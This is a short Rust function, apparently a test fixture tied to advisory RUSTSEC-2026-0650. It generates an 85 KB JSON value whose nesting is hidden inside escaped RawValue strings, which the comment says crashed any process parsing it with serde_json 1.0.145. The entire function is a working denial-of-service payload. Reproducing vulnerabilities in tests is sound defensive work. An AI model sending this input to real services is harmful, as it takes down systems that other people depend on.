/// A JSON value of 85 KB that hid its depth from the parser of serde_json 1.0.145
/// and so ended the whole process that read it (RUSTSEC-2026-0650).
pub fn hidden_nesting() -> String {
    let mut nested = "1".to_string();
    for _ in 0..200 {
        let text = format!("{}{nested}{}", "[".repeat(120), "]".repeat(120))
            .replace('\\', "\\u005c")
            .replace('"', "\\u0022");
        nested = format!(r#"{{"$serde_json::private::RawValue":"{text}"}}"#);
    }
    nested
}
